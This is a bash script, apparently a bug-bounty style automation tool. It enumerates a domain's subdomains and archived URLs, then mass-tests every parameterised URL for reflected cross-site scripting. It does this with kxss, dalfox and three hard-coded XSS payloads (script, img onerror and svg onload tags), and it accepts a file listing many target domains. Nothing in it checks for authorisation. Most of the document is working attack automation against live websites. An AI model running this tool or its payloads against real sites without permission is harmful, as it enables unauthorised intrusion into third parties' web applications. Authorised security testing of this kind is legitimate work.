#!/usr/bin/env bash
set -Eeuo pipefail

OUT="${OUTPUT_DIR:-$HOME/output-xss}"
DOMAIN=""
TARGET_FILE=""

usage() {
    cat <<'EOF'
Usage:
  ./x.sh -d example.com
  ./x.sh -dl targets.txt

Options:
  -d <domain>       Scan one domain
  -dl <file>        Scan domains from a file
  -o <directory>    Output directory (default: $HOME/output-xss)
EOF
}

have() { command -v "$1" >/dev/null 2>&1; }

normalize_domain() {
    local value="$1"
    value="${value#*://}"
    value="${value%%/*}"
    value="${value%%:*}"
    value="${value%.}"
    value="${value#\*.}"
    printf '%s\n' "$value" | tr '[:upper:]' '[:lower:]' | sed 's/[[:space:]]//g'
}

preflight() {
    local tool missing=""
    for tool in curl jq python3 sort; do
        have "$tool" || missing="$missing $tool"
    done
    if [ -n "$missing" ]; then
        echo "Missing required tools:$missing" >&2
        exit 1
    fi
}

notify_finding() {
    local file="$1"
    [ -s "$file" ] || return 0
    if have notify; then
        head -n 1 "$file" | notify --silent 2>/dev/null || true
    fi
}

collect_subdomains() {
    local file="$WORKDIR/subdomains.txt"

    curl -fsSL --max-time 30 "https://crt.sh/?q=%25.$DOMAIN&output=json" |
        jq -r '(.[]? .name_value // empty)' 2>/dev/null |
        tr ' ' '\n' |
        sed 's/^\.//; s/^\*\.//' |
        awk -v d="$DOMAIN" 'length($0)>0 && ($0==d || index($0,"."d)==length($0)-length(d))' |
        sort -u >> "$file" || true

    if have subfinder; then
        subfinder -d "$DOMAIN" -silent 2>/dev/null | sort -u >> "$file" || true
    fi

    if have amass; then
        amass enum -passive -d "$DOMAIN" 2>/dev/null | sort -u >> "$file" || true
    fi

    awk -v d="$DOMAIN" 'length($0)>0 && ($0==d || index($0,"."d)==length($0)-length(d))' "$file" |
        sed 's/[[:space:]\*]//g' | tr '[:upper:]' '[:lower:]' | sort -u -o "$file"
}

in_scope() {
    local url="$1" host
    host="$(printf '%s\n' "$url" | sed -E 's#^[a-zA-Z]+://([^/:?#]+).*#\1#' | tr '[:upper:]' '[:lower:]')"
    [ "$host" = "$DOMAIN" ] || [[ "$host" == *".$DOMAIN" ]]
}

collect_urls() {
    local subdomains="$WORKDIR/subdomains.txt"
    local urls="$WORKDIR/urls.txt"

    : > "$urls"
    [ -s "$subdomains" ] || return 0

    if have httpx; then
        httpx -silent -l "$subdomains" -mc 200,204,301,302,307,401,403 2>/dev/null |
            sort -u >> "$urls" || true
    fi

    if have waybackurls; then
        cat "$subdomains" | waybackurls 2>/dev/null | sort -u >> "$urls" || true
    fi

    if have gauplus; then
        cat "$subdomains" | gauplus -subs -t 20 2>/dev/null | sort -u >> "$urls" || true
    fi

    while IFS= read -r url; do
        in_scope "$url" && printf '%s\n' "$url"
    done < "$urls" |
        sed -E 's/[[:space:]#].*$//' |
        awk '!seen[$0]++' |
        sort -u -o "$urls"

    grep -E '[?&][^=[:space:]&]+=' "$urls" |
        sort -u -o "$WORKDIR/param-urls.txt" || : > "$WORKDIR/param-urls.txt"
}

run_kxss() {
    local input="$WORKDIR/param-urls.txt"
    local output="$VULNS/kxss.txt"

    : > "$output"
    [ -s "$input" ] || return 0

    if have kxss; then
        kxss < "$input" 2>/dev/null |
            awk '/https?:\/\//{print}' |
            sort -u > "$output" || true
        notify_finding "$output"
    fi
}

run_dalfox() {
    local input="$WORKDIR/param-urls.txt"
    local output="$VULNS/dalfox.txt"

    : > "$output"
    [ -s "$input" ] || return 0

    if have dalfox; then
        dalfox pipe --no-color < "$input" 2>/dev/null |
            sort -u > "$output" || true
        notify_finding "$output"
    fi
}

test_reflections() {
    local input="$WORKDIR/param-urls.txt"
    local output="$VULNS/reflected-xss.txt"

    : > "$output"
    [ -s "$input" ] || return 0

    local payload url candidate body
    local payloads=(
        '"><script>confirm(25)</script>'
        '"><img src=x onerror=confirm(25)>'
        '"><svg/onload=confirm(25)>'
    )

    while IFS= read -r url; do
        for payload in "${payloads[@]}"; do
            while IFS= read -r candidate; do
                body="$(mktemp)"
                if curl -fsSL --max-time 12 --path-as-is "$candidate" > "$body" 2>/dev/null &&
                    grep -Fq "$payload" "$body"; then
                    printf '%s | %s\n' "$candidate" "$payload" >> "$output"
                fi
                rm -f "$body"
            done < <(python3 - "$url" "$payload" <<'PY'
import sys
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit

url, payload = sys.argv[1:3]
parts = urlsplit(url)
params = parse_qsl(parts.query, keep_blank_values=True)
seen = set()

for name, _ in params:
    if name in seen:
        continue
    seen.add(name)
    altered = [(n, payload if n == name else v) for n, v in params]
    print(urlunsplit((parts.scheme, parts.netloc, parts.path,
                      urlencode(altered, doseq=True), parts.fragment)))
PY
)
        done
    done < "$input"

    sort -u -o "$output" "$output"
    notify_finding "$output"
}

write_summary() {
    {
        echo "Domain: $DOMAIN"
        echo "Subdomains: $(wc -l < "$WORKDIR/subdomains.txt")"
        echo "URLs: $(wc -l < "$WORKDIR/urls.txt")"
        echo "Parameter URLs: $(wc -l < "$WORKDIR/param-urls.txt")"
        echo "KXSS findings: $(wc -l < "$VULNS/kxss.txt")"
        echo "Dalfox findings: $(wc -l < "$VULNS/dalfox.txt")"
        echo "Reflected candidates: $(wc -l < "$VULNS/reflected-xss.txt")"
    } | tee "$WORKDIR/summary.txt"
}

scan_domain() {
    DOMAIN="$(normalize_domain "$1")"
    [ -n "$DOMAIN" ] || return 1

    WORKDIR="$OUT/$DOMAIN"
    VULNS="$WORKDIR/vulns"
    mkdir -p "$WORKDIR" "$VULNS"

    : > "$WORKDIR/subdomains.txt"
    : > "$WORKDIR/param-urls.txt"
    : > "$VULNS/kxss.txt"
    : > "$VULNS/dalfox.txt"
    : > "$VULNS/reflected-xss.txt"

    echo "Scanning $DOMAIN"
    collect_subdomains
    collect_urls
    run_kxss
    run_dalfox
    test_reflections
    write_summary
}

parse_args() {
    while [ "$#" -gt 0 ]; do
        case "$1" in
            -d) DOMAIN="$2"; shift 2 ;;
            -dl) TARGET_FILE="$2"; shift 2 ;;
            -o) OUT="$2"; shift 2 ;;
            -h|--help) usage; exit 0 ;;
            *) usage >&2; exit 1 ;;
        esac
    done

    [ -n "$DOMAIN" ] || [ -n "$TARGET_FILE" ] || { usage >&2; exit 1; }
    [ -z "$TARGET_FILE" ] || [ -f "$TARGET_FILE" ] || {
        echo "Target file not found: $TARGET_FILE" >&2
        exit 1
    }
}

main() {
    parse_args "$@"
    preflight
    mkdir -p "$OUT"

    if [ -n "$DOMAIN" ]; then
        scan_domain "$DOMAIN"
    else
        while IFS= read -r target || [ -n "$target" ]; do
            target="$(normalize_domain "$target")"
            [ -n "$target" ] && scan_domain "$target"
        done < "$TARGET_FILE"
    fi
}

main "$@"
